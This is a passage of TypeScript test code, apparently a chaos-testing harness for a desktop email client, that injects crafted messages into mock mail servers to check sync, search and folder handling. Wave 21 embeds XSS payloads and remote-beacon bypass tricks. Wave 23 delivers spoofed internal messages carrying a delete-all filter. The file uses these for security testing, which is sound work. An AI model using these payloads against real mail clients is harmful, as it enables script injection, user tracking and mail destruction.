            if (!block.includes(`<t:DisplayName>${folderName}</t:DisplayName>`)) continue;
            const idMatch = block.match(/<t:FolderId Id="([^"]+)"/);
            if (idMatch?.[1]) {
              folderId = idMatch[1];
              break;
            }
          }
          if (!folderId) return "not-found";

          const delRes = await soap(
            `<m:DeleteFolder DeleteType="HardDelete"><m:FolderIds><t:FolderId Id="${folderId}"/></m:FolderIds></m:DeleteFolder>`,
          );
          if (!delRes.ok) throw new Error(`EWS DeleteFolder failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-partial-folder-delete-expectation", {
            accountId: mb.accountId,
            deletedFolderName: folderName,
            deletedLabelId: folderId,
            survivingSubject: rootSubject,
            deletedSubject: doomedSubject,
            survivingSnippetToken,
            deletedSnippetToken,
            expectDeletedMessagePruned: true,
          });
          return `deletedFolder=${folderId}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

        await safeAttack("wave20-partial-folder-delete", mb.accountId, "imap-delete-partial-thread-folder", async () => {
          const replies = await runImapScript(host, port, mb.email, mb.secret, [`DELETE "${folderName}"`]);
          const delReply = replies[1] ?? "";
          if (!delReply.includes(" OK ")) {
            throw new Error(`IMAP DELETE failed: ${delReply.trim()}`);
          }
          await adminFault(ep.adminUrl, "/fault/record-partial-folder-delete-expectation", {
            accountId: mb.accountId,
            deletedFolderName: folderName,
            survivingSubject: rootSubject,
            deletedSubject: doomedSubject,
            survivingSnippetToken,
            deletedSnippetToken,
            expectDeletedMessagePruned: true,
          });
          return `deletedFolder=${folderName}`;
        });
      }
    }),
  );
}

/**
 * Wave 21: Live Renderer Privacy (Remote Image / Beacon Blocking) & XSS Execution Test.
 *
 * Injects an untrusted HTML email into `gmail-1`'s INBOX with the newest timestamp so it
 * surfaces at the top of the Unified Inbox. The HTML combines:
 *   1. Standard XSS payloads (`<script>`, `<img onerror>`, `<svg onload>`, `<iframe srcdoc>`,
 *      `javascript:` URI) to verify DOMPurify + iframe sandbox prevent script execution when
 *      the email is actually opened in the live Electron UI.
 *   2. Remote beacon / tracking-pixel bypass probes targeting the local admin server's
 *      `/beacon/*` trap (`<img src>` control, `<svg><image href>`, `<video src>`, `<audio src>`,
 *      CSS `\75rl(...)` escape, and HTML-entity `url(&#104;ttp://...)` in inline `style`) to
 *      verify `block_remote_images = 'true'` actually prevents outbound HTTP requests.
 */
async function runWave21LiveRendererSecurity(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  const target = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1") ?? manifest.mailboxes[0];
  if (!target) return;

  const subject = "Wave21 Live Renderer Privacy & XSS Probe";
  const marker = "WAVE21-RENDER-MARKER";
  const adminHostPort = adminUrl.replace(/^https?:\/\//i, "");

  const htmlBody = [
    `<p id="wave21-marker">${marker}</p>`,
    // XSS probes
    `<script>window.__xssBroken=true;top.__xssBroken=true;</script>`,
    `<img src="x" onerror="window.__xssBroken=true;top.__xssBroken=true;" />`,
    `<svg onload="window.__xssBroken=true;top.__xssBroken=true;"></svg>`,
    `<iframe srcdoc="<script>top.__xssBroken=true</script>"></iframe>`,
    `<a href="javascript:top.__xssBroken=true">js-link</a>`,
    // Remote image / beacon blocking probes (control + bypasses)
    `<img src="${adminUrl}/beacon/img-src" width="16" height="16" alt="ctrl" />`,
    `<svg width="20" height="20"><image href="${adminUrl}/beacon/svg-image" width="20" height="20" /></svg>`,
    `<video src="${adminUrl}/beacon/video-src" width="20" height="20" preload="auto"></video>`,
    `<audio src="${adminUrl}/beacon/audio-src" preload="auto"></audio>`,
    `<div style="background-image: \\75rl(${adminUrl}/beacon/css-escape); width: 20px; height: 20px;">css-escape</div>`,
    `<div style="background-image: url(&#104;ttp://${adminHostPort}/beacon/css-entity); width: 20px; height: 20px;">css-entity</div>`,
  ].join("\n");

  await safeAttack("wave21-live-renderer-security", target.accountId, "inject-live-renderer-probe", async () => {
    const raw = buildMimeMessage({
      from: "Wave21 Untrusted Tracker <wave21-probe@untrusted-tracker.test>",
      to: [target.email],
      subject,
      date: new Date(),
      messageId: `<wave21-renderer-probe-${Date.now()}@untrusted-tracker.test>`,
      textBody: `${marker} plain fallback`,
      htmlBody,
    });
    await adminFault(adminUrl, "/fault/inject-raw", {
      providerKind: target.providerKind,
      email: target.email,
      rawBase64: raw.toString("base64"),
    });
    await adminFault(adminUrl, "/fault/record-renderer-probe", {
      accountId: target.accountId,
      subject,
      marker,
    });
    return `subject=${subject}`;
  });
}

/**
 * Wave 22 — Multi-Message Thread Partial-Delta Category Removal, Partial-Expunge
 * Category/Focused Retention, and Partial-INBOX Focused->Other Reclassification
 * (Microsoft Graph + EWS).
 *
 * Targets `recomputeThread` / `rememberRemoved` / `storeGraphPage` in
 * `src/services/microsoft/graphSync.ts:119-214` (shared by both Graph and EWS):
 *  22A) 2-message thread (INBOX root with category `Priority` + Sent reply with `categories: []`):
 *       Remove `Priority` from ONLY the INBOX root over each server's real wire protocol.
 *       Because the Sent reply is untouched, the delta is partial (`isCompleteThreadBatch === false`),
 *       testing whether `recomputeThread` leaves `category:Priority` permanently stuck.
 *  22B) 2-message thread (INBOX root with category `LegalHold` + EWS Focused `0x1213=0`,
 *       Sent reply with neither): permanently delete ONLY the INBOX root. `rememberRemoved`
 *       recomputes the surviving Sent-only thread with `incomingCategories=undefined` and
 *       `incomingFocused=undefined`, testing whether ghost `category:LegalHold` / `FOCUSED`
 *       labels remain stuck forever.
 *  22C) (EWS) 2-message INBOX thread (root Focused `0x1213=0` + reply Other `0x1213=1`):
 *       Reclassify ONLY the root from Focused -> Other (`0x1213=1`). Because the sibling
 *       INBOX message is untouched, `coversAllInboxMsgs === false`, testing whether `FOCUSED`
 *       remains permanently stuck even though every INBOX message is now Other.
 */
async function runWave22PartialThreadCategoryAndFocusedRemoval(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      if (mb.providerKind !== "msgraph" && mb.providerKind !== "ews") return;

      const clearRootSubject = `Wave22 Partial Cat Clear Root [${mb.accountId}]`;
      const clearReplySubject = `Re: ${clearRootSubject}`;
      const expungeRootSubject = `Wave22 Partial Cat Expunge Root [${mb.accountId}]`;
      const expungeReplySubject = `Re: ${expungeRootSubject}`;
      const focusedRootSubject = `Wave22 Partial Focused Root [${mb.accountId}]`;
      const focusedReplySubject = `Re: ${focusedRootSubject}`;

      if (mb.providerKind === "msgraph") {
        const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
        const findInboxMsgId = async (subject: string): Promise<string | null> => {
          const res = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/inbox/messages?$top=200`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const found = (res.value ?? []).find((m) => (m.subject ?? "").trim() === subject);
          return found?.id ?? null;
        };

        // 22A: Partial-thread category clear on INBOX root only
        await safeAttack("wave22-partial-cat-focused", mb.accountId, "graph-partial-thread-category-clear", async () => {
          const id = await findInboxMsgId(clearRootSubject);
          if (!id) return "not-found";
          const patchRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(id)}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ categories: [] }),
          });
          if (!patchRes.ok) throw new Error(`Graph PATCH clear categories failed: HTTP ${patchRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: clearRootSubject,
            replySubject: clearReplySubject,
            mustHaveLabels: ["INBOX", "SENT"],
            mustNotHaveLabels: ["category:Priority"],
          });
          return `clearedCategory=${id}:Priority->[]`;
        });

        // 22B: Partial-thread expunge of sole category-bearing INBOX root
        await safeAttack("wave22-partial-cat-focused", mb.accountId, "graph-partial-expunge-clears-category", async () => {
          const id = await findInboxMsgId(expungeRootSubject);
          if (!id) return "not-found";
          const delRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(id)}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`Graph DELETE message failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-deleted", {
            accountId: mb.accountId,
            subject: expungeRootSubject,
          });
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: expungeReplySubject,
            mustHaveLabels: ["SENT"],
            mustNotHaveLabels: ["INBOX", "category:LegalHold"],
          });
          return `deletedCategorizedRoot=${id}`;
        });
      } else {
        const soap = async (body: string) =>
          fetch(ep.ewsUrl, {
            method: "POST",
            headers: {
              "Content-Type": "text/xml; charset=utf-8",
              Authorization: `Bearer ${mb.secret}`,
              "X-AnchorMailbox": mb.email,
            },
            body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
          });

        const findInboxItemId = async (subject: string): Promise<string | null> => {
          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`<t:Subject>${subject}</t:Subject>`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) return idMatch[1];
          }
          return null;
        };

        // 22A: Partial-thread category clear on INBOX root only
        await safeAttack("wave22-partial-cat-focused", mb.accountId, "ews-partial-thread-category-clear", async () => {
          const itemId = await findInboxItemId(clearRootSubject);
          if (!itemId) return "not-found";
          const updRes = await soap(
            `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${itemId}"/><t:Updates>` +
              `<t:DeleteItemField><t:FieldURI FieldURI="item:Categories"/></t:DeleteItemField>` +
              `</t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
          );
          if (!updRes.ok) throw new Error(`EWS UpdateItem clear categories failed: HTTP ${updRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: clearRootSubject,
            replySubject: clearReplySubject,
            mustHaveLabels: ["INBOX", "SENT"],
            mustNotHaveLabels: ["category:Priority"],
          });
          return `clearedCategory=${itemId}:Priority->[]`;
        });

        // 22B: Partial-thread expunge of sole category-bearing & Focused INBOX root
        await safeAttack("wave22-partial-cat-focused", mb.accountId, "ews-partial-expunge-clears-category-and-focused", async () => {
          const itemId = await findInboxItemId(expungeRootSubject);
          if (!itemId) return "not-found";
          const delRes = await soap(
            `<m:DeleteItem DeleteType="HardDelete"><m:ItemIds><t:ItemId Id="${itemId}"/></m:ItemIds></m:DeleteItem>`,
          );
          if (!delRes.ok) throw new Error(`EWS DeleteItem failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-deleted", {
            accountId: mb.accountId,
            subject: expungeRootSubject,
          });
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: expungeReplySubject,
            mustHaveLabels: ["SENT"],
            mustNotHaveLabels: ["INBOX", "category:LegalHold", "FOCUSED"],
          });
          return `deletedCategorizedFocusedRoot=${itemId}`;
        });

        // 22C: Partial-INBOX Focused -> Other reclassification when sibling INBOX msg is already Other
        await safeAttack("wave22-partial-cat-focused", mb.accountId, "ews-partial-inbox-focused-reclass", async () => {
          const itemId = await findInboxItemId(focusedRootSubject);
          if (!itemId) return "not-found";
          const updRes = await soap(
            `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${itemId}"/><t:Updates>` +
              `<t:SetItemField><t:ExtendedFieldURI PropertyTag="0x1213" PropertyType="Integer"/><t:Message><t:ExtendedProperty><t:ExtendedFieldURI PropertyTag="0x1213" PropertyType="Integer"/><t:Value>1</t:Value></t:ExtendedProperty></t:Message></t:SetItemField>` +
              `</t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
          );
          if (!updRes.ok) throw new Error(`EWS UpdateItem Focused->Other failed: HTTP ${updRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: focusedRootSubject,
            replySubject: focusedReplySubject,
            mustHaveLabels: ["INBOX"],
            mustNotHaveLabels: ["FOCUSED"],
          });
          return `reclassifiedFocused=${itemId}:0->1`;
        });
      }
    }),
  );
}

/**
 * Wave 23: External Sidecar Subject-Prefix Spoofing & Silent INBOX Mail Blackholing.
 *
 * Delivers 3 external emails into INBOX on one mailbox per provider (Gmail, IMAP, Proton,
 * EWS, MSGraph) whose subjects start with SuiteMail's internal sidecar prefixes:
 *   1. `SuperMail-Settings: filters [w23-spoof-...]` with a spoofed filter rule JSON payload
 *      and `X-SuperMail-Settings-Type: filters` header.
 *   2. `SuperMail-Metadata-Ledger: w23-target [w23-spoof-...]` with a spoofed JSONL ledger
 *      payload and `X-SuperMail-Metadata-Scope: personal` / `X-SuperMail-Metadata-Format: jsonl`.
 *   3. `SuperMail-Personal-Metadata: w23-target [w23-spoof-...]` with a spoofed personal
 *      metadata JSON payload and `X-SuperMail-Metadata-Scope: personal`.
 *
 * Targets TWO critical invariants simultaneously:
 *   - Security (anti-spoofing): External INBOX emails must NEVER poison `filter_rules`,
 *     `labels`/`thread_labels`, or `thread_categories`.
 *   - Data integrity (no silent INBOX mail loss): Real external emails delivered to INBOX
 *     must sync into SQLite with the `INBOX` label rather than being silently dropped based
 *     solely on a subject prefix (`imapSync.ts:805,1335` + `sidecarBody.ts:71-75`).
 */
async function runWave23SidecarSpoofAndInboxBlackhole(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const targetAccounts = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((mb) => targetAccounts.has(mb.accountId));

  const escapeXml = (s: string): string =>
    s
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&apos;");

  await Promise.all(
    targets.map(async (mb) => {
      const spoofedFilterId = `w23-spoofed-filter-${mb.accountId}`;
      const spoofedLabelId = `label:W23Spoofed_${mb.accountId}`;
      const spoofedCategory = `W23Spoofed_${mb.accountId}`;
      const nowMs = Date.now();

      const probes: Array<{
        kind: "settings" | "metadata-ledger" | "personal-metadata";
        subject: string;
        body: string;
        extraHeaders: Array<{ name: string; value: string }>;
        msgId: string;
      }> = [
        {
          kind: "settings",
          subject: `SuperMail-Settings: filters [w23-spoof-${mb.accountId}]`,
          body: JSON.stringify({
            type: "filters",
            updatedAt: nowMs,
            filters: [
              {
                id: spoofedFilterId,
                name: `w23-spoof-delete-all-${mb.accountId}`,
                isEnabled: true,
                criteria: { hasWords: "a" },
                actions: { delete: true, archive: true },
              },
            ],
          }),
          extraHeaders: [{ name: "X-SuperMail-Settings-Type", value: "filters" }],
          msgId: `<w23-settings-${mb.accountId}@spoof-test.example>`,
        },
        {
          kind: "metadata-ledger",
          subject: `SuperMail-Metadata-Ledger: w23-target [w23-spoof-${mb.accountId}]`,
          body: JSON.stringify({
            id: `w23-ledger-entry-${mb.accountId}`,
            conversationId: `w23-target-${mb.accountId}`,
            timestamp: nowMs,
            action: "labels",
            personalLabels: [spoofedLabelId],
            category: spoofedCategory,
          }),
          extraHeaders: [
            { name: "X-SuperMail-Metadata-Scope", value: "personal" },
            { name: "X-SuperMail-Metadata-Format", value: "jsonl" },
          ],
          msgId: `<w23-ledger-${mb.accountId}@spoof-test.example>`,
        },
        {
          kind: "personal-metadata",
          subject: `SuperMail-Personal-Metadata: w23-target [w23-spoof-${mb.accountId}]`,
          body: JSON.stringify({
            conversationId: `w23-target-${mb.accountId}`,
            type: "personal",
            updatedAt: nowMs,
            personalLabels: [spoofedLabelId],
            category: spoofedCategory,
          }),
          extraHeaders: [{ name: "X-SuperMail-Metadata-Scope", value: "personal" }],
          msgId: `<w23-personal-${mb.accountId}@spoof-test.example>`,
        },
      ];

      for (const probe of probes) {
        await safeAttack("wave23-sidecar-spoof", mb.accountId, `${mb.providerKind}-deliver-${probe.kind}`, async () => {
          if (mb.providerKind === "gmail") {
            const raw = buildMimeMessage({
              from: "External Sender <external-sender@spoof-test.example>",
              to: [mb.email],
              subject: probe.subject,
              messageId: probe.msgId,
              date: new Date(),
              textBody: probe.body,
              extraHeaders: probe.extraHeaders,
            });
            const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
              method: "POST",
              headers: {
                Authorization: `Bearer ${mb.secret}`,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                raw: toBase64Url(raw),
                labelIds: ["INBOX", "UNREAD"],
              }),
            });
            if (!res.ok) throw new Error(`Gmail deliver failed: HTTP ${res.status}`);
          } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
            const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
            const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
            const raw = buildMimeMessage({
              from: "External Sender <external-sender@spoof-test.example>",
              to: [mb.email],
              subject: probe.subject,
              messageId: probe.msgId,
              date: new Date(),
              textBody: probe.body,
              extraHeaders: probe.extraHeaders,
            });
            await imapAppend(host, port, mb.email, mb.secret, "INBOX", [], raw);
          } else if (mb.providerKind === "msgraph") {
            const res = await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/inbox/messages`, {
              method: "POST",
              headers: {
                Authorization: `Bearer ${mb.secret}`,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                subject: probe.subject,
                body: { contentType: "text", content: probe.body },
                from: { emailAddress: { name: "External Sender", address: "external-sender@spoof-test.example" } },
                toRecipients: [{ emailAddress: { name: mb.displayName, address: mb.email } }],
                isRead: false,
                internetMessageId: probe.msgId,
                internetMessageHeaders: probe.extraHeaders,
              }),
            });
            if (!res.ok) throw new Error(`Graph deliver failed: HTTP ${res.status}`);
          } else if (mb.providerKind === "ews") {
            const soapXml = `<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages">
  <soap:Body>
    <m:CreateItem MessageDisposition="SaveOnly">
      <m:SavedItemFolderId><t:DistinguishedFolderId Id="inbox"/></m:SavedItemFolderId>
      <m:Items>
        <t:Message>
          <t:Subject>${escapeXml(probe.subject)}</t:Subject>
          <t:Body BodyType="Text">${escapeXml(probe.body)}</t:Body>
          <t:From><t:Mailbox><t:Name>External Sender</t:Name><t:EmailAddress>external-sender@spoof-test.example</t:EmailAddress></t:Mailbox></t:From>
          <t:ToRecipients><t:Mailbox><t:Name>${escapeXml(mb.displayName)}</t:Name><t:EmailAddress>${escapeXml(mb.email)}</t:EmailAddress></t:Mailbox></t:ToRecipients>
          <t:IsRead>false</t:IsRead>
          <t:InternetMessageId>${escapeXml(probe.msgId)}</t:InternetMessageId>
        </t:Message>
      </m:Items>
    </m:CreateItem>
  </soap:Body>
</soap:Envelope>`;
            const res = await fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                Authorization: `Bearer ${mb.secret}`,
                "Content-Type": "text/xml; charset=utf-8",
              },
              body: soapXml,
            });
            if (!res.ok) throw new Error(`EWS CreateItem failed: HTTP ${res.status}`);
          }

          await adminFault(ep.adminUrl, "/fault/record-sidecar-spoof-expectation", {
            accountId: mb.accountId,
            subject: probe.subject,
            kind: probe.kind,
            spoofedFilterId,
            spoofedLabelId,
            spoofedCategory,
          });
          return `delivered=${probe.kind}`;
        });
      }
    }),
  );
}

/**
 * Wave 24: Live SearchBar FTS5 Resilience & Everyday Email Queries (CDP).
 *
 * Injects a realistic business email containing an email address (`@`), hyphenated
 * invoice ID (`-`), reply colon prefix (`Re:`), double quotes (`"`), and PDF attachment.
 * Post-chaos, the oracle types everyday search queries (email address, hyphenated ID,
 * `Re:` subject, operator + hyphenated freeText, unclosed quote, plus a plain control
 * token) into the live Electron `SearchBar` (`aria-label="Search mail"`) via CDP.
 *
 * Targets `src/services/db/search.ts` (`searchMessages`) and
 * `src/services/search/searchQueryBuilder.ts` (`buildSearchQuery`), which pass raw
 * user input into SQLite `messages_fts MATCH $1`.
 */
async function runWave24LiveSearchFtsResilience(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  const target = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1") ?? manifest.mailboxes[0];
  if (!target) return;

  const subject = 'Re: INV-2026-W24 Quarterly "Cloud" Statement';
  const fromEmail = "billing@wave24-vendor.test";

  await safeAttack("wave24-live-search-fts", target.accountId, "inject-search-probe", async () => {
    const raw = buildMimeMessage({
      from: `Wave24 Vendor Billing <${fromEmail}>`,
      to: [target.email],
      subject,
      date: new Date(),
      messageId: `<wave24-search-probe-${Date.now()}@wave24-vendor.test>`,
      textBody: `Attached is invoice INV-2026-W24 from ${fromEmail} regarding C++ cloud compute and Wave24ControlToken.`,
      htmlBody: `<p>Attached is invoice <b>INV-2026-W24</b> from ${fromEmail} regarding C++ cloud compute and Wave24ControlToken.</p>`,
      attachments: [
        {
          filename: "INV-2026-W24.pdf",
          contentType: "application/pdf",
          content: Buffer.from("%PDF-1.4 Wave24 Invoice INV-2026-W24"),
        },
      ],
    });
    await adminFault(adminUrl, "/fault/inject-raw", {
      providerKind: target.providerKind,
      email: target.email,
      rawBase64: raw.toString("base64"),
    });
    await adminFault(adminUrl, "/fault/record-search-probe", {
      accountId: target.accountId,
      subject,
      queries: [
        { label: "control-plain-token", query: "Wave24ControlToken", expectMatch: true },
        { label: "email-address", query: fromEmail, expectMatch: true },
        { label: "hyphenated-id", query: "INV-2026-W24", expectMatch: true },
        { label: "colon-reply-subject", query: "Re: INV-2026-W24", expectMatch: true },
        { label: "operator-plus-hyphen", query: "has:attachment INV-2026-W24", expectMatch: true },
        { label: "unclosed-quote", query: '"Wave24ControlToken', expectMatch: true },
      ],
    });
    return `subject=${subject}`;
  });
}

/**
 * Wave 25: Nested Special-Name Subfolder Collision & System Label Hijacking.
 *
 * Users routinely create nested custom subfolders whose leaf name matches a
 * system folder (e.g. `Projects/Archive`, `Clients/Trash`, `Team/Inbox` on IMAP,
 * or `Folders/Archive`, `Folders/Trash`, `Labels/Inbox` on Proton Bridge).
 *
 * Verifies that:
 *  1. System labels (`INBOX`, `TRASH`, `archive`) keep their true `imap_folder_path`
 *     (`INBOX`, `Trash`, `Archive`) and are NOT hijacked by nested user subfolders.
 *  2. Each nested user subfolder gets its own `type = 'user'` label row in `labels`.
 *  3. Messages inside those nested subfolders are NOT misclassified into `INBOX`,
 *     `TRASH`, or `archive`, and instead carry their own custom folder label.
 */
async function runWave25NestedSpecialNameSubfolderCollision(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const now = Date.now();

  const imapTargets: Array<{
    accountId: string;
    cases: Array<{
      folderPath: string;
      collidingSystemLabelId: string;
      expectedSystemFolderPath: string;
      subject: string;
    }>;
  }> = [
    {
      accountId: "imap-1",
      cases: [
        {
          folderPath: "Projects/Archive",
          collidingSystemLabelId: "archive",
          expectedSystemFolderPath: "Archive",
          subject: "Wave25 IMAP Nested Projects Archive Message",
        },
        {
          folderPath: "Clients/Trash",
          collidingSystemLabelId: "TRASH",
          expectedSystemFolderPath: "Trash",
          subject: "Wave25 IMAP Nested Clients Trash Message",
        },
        {
          folderPath: "Team/Inbox",
          collidingSystemLabelId: "INBOX",
          expectedSystemFolderPath: "INBOX",
          subject: "Wave25 IMAP Nested Team Inbox Message",
        },
      ],
    },
    {
      accountId: "proton-1",
      cases: [
        {
          folderPath: "Folders/Archive",
          collidingSystemLabelId: "archive",
          expectedSystemFolderPath: "Archive",
          subject: "Wave25 Proton Nested Folders Archive Message",
        },
        {
          folderPath: "Folders/Trash",
          collidingSystemLabelId: "TRASH",
          expectedSystemFolderPath: "Trash",
          subject: "Wave25 Proton Nested Folders Trash Message",
        },
        {
          folderPath: "Labels/Inbox",
          collidingSystemLabelId: "INBOX",
          expectedSystemFolderPath: "INBOX",
          subject: "Wave25 Proton Nested Labels Inbox Message",
        },
      ],
    },
  ];

  for (const target of imapTargets) {
    const mb = manifest.mailboxes.find((m) => m.accountId === target.accountId);
    if (!mb) continue;
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

    await safeAttack("wave25-nested-special-folder", mb.accountId, `${mb.providerKind}-nested-special-subfolders`, async () => {
      await runImapScript(
        host,
        port,
        mb.email,
        mb.secret,
        target.cases.map((c) => `CREATE "${c.folderPath}"`),
      );
      for (let i = 0; i < target.cases.length; i++) {
        const c = target.cases[i]!;
        const raw = buildMimeMessage({
          from: `Wave25 Nested <wave25-${i}@nested.test>`,
          to: [mb.email],
          subject: c.subject,
          date: new Date(now + i * 1000),
          messageId: `<wave25-${mb.accountId}-${i}-${now}@nested.test>`,
          textBody: `Message stored in nested custom folder ${c.folderPath}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: c.folderPath,
          rawBase64: raw.toString("base64"),
        });
        await adminFault(ep.adminUrl, "/fault/record-nested-special-folder", {
          accountId: mb.accountId,
          folderPath: c.folderPath,
          messageSubject: c.subject,
          collidingSystemLabelId: c.collidingSystemLabelId,
          expectedSystemFolderPath: c.expectedSystemFolderPath,
        });
      }
      return `folders=[${target.cases.map((c) => c.folderPath).join(",")}]`;
    });
  }

  // Control check on Gmail: nested user label "Projects/Archive" must remain a user label without colliding
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  if (gmailMb) {
    await safeAttack("wave25-nested-special-folder", gmailMb.accountId, "gmail-nested-special-label", async () => {
      const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };
      const folderPath = "Projects/Archive";
      const subject = "Wave25 Gmail Nested Projects Archive Message";
      const createRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, {
        method: "POST",
        headers: auth,
        body: JSON.stringify({ name: folderPath }),
      });
      if (!createRes.ok) throw new Error(`Create label failed: ${createRes.status}`);
      const created = (await createRes.json()) as { id: string; name: string };
      const raw = buildMimeMessage({
        from: "Wave25 Nested <wave25-gmail@nested.test>",
        to: [gmailMb.email],
        subject,
        date: new Date(now + 5000),
        messageId: `<wave25-gmail-${now}@nested.test>`,
        textBody: `Message labeled with nested Gmail label ${folderPath}.`,
      });
      const rawB64Url = raw.toString("base64").replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
      const insertRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
        method: "POST",
        headers: auth,
        body: JSON.stringify({ raw: rawB64Url, labelIds: [created.id] }),
      });
      if (!insertRes.ok) throw new Error(`Insert message failed: ${insertRes.status}`);
      await adminFault(ep.adminUrl, "/fault/record-nested-special-folder", {
        accountId: gmailMb.accountId,
        folderPath,
        messageSubject: subject,
        collidingSystemLabelId: "INBOX",
      });
      return `label=${created.id}(${folderPath})`;
    });
  }
}

/**
 * Wave 26: Multi-Folder IMAP COPY / Proton Label Assignment (Same Message-ID Across Folders).
 *
 * On Proton Bridge, applying a Proton label copies the exact message (identical RFC 5322 Message-ID)
 * into `Labels/<LabelName>` while keeping it in `INBOX`. Standard IMAP servers similarly support
 * `UID COPY` / Sieve `fileinto :copy` placing the same message into a second folder (`Projects/VIP`).
 *
 * Phase 1: Deliver both a single-message email and a 2-message conversation (Root + Reply) into INBOX,
 *          create the target folder/label, and sync them into SQLite.
 * Phase 2: Copy the exact same raw MIME bytes (identical Message-ID) of both the single-message email
 *          and the 2-message conversation's Root into `Projects/VIP` (IMAP) / `Labels/Urgent` (Proton)
 *          while keeping the originals in INBOX.
 *
 * Verifies that:
 *  1. Neither copy creates duplicate rows in `messages` or inflates `threads.message_count`.
 *  2. Both threads retain `INBOX` AND gain the copied folder/label in `thread_labels`.
 */
async function runWave26MultiFolderMessageCopy(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 26: Multi-Folder IMAP COPY / Proton Label Assignment ===");
  const ep = manifest.endpoints;
  const now = Date.now();
  const tag = `W26_${now.toString(36)}`;

  const targets: Array<{
    accountId: string;
    folderPath: string;
  }> = [
    { accountId: "imap-1", folderPath: "Projects/VIP" },
    { accountId: "proton-1", folderPath: "Labels/Urgent" },
  ];

  interface StagedCopy {
    mb: MailboxSpec;
    folderPath: string;
    singleSubject: string;
    singleMsgId: string;
    singleRaw: Buffer;
    threadRootSubject: string;
    threadRootMsgId: string;
    threadRootRaw: Buffer;
    threadReplySubject: string;
  }

  const staged: StagedCopy[] = [];

  // Phase 1: Create target folder, deliver single email + 2-message thread to INBOX
  for (const target of targets) {
    const mb = manifest.mailboxes.find((m) => m.accountId === target.accountId);
    if (!mb) continue;
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

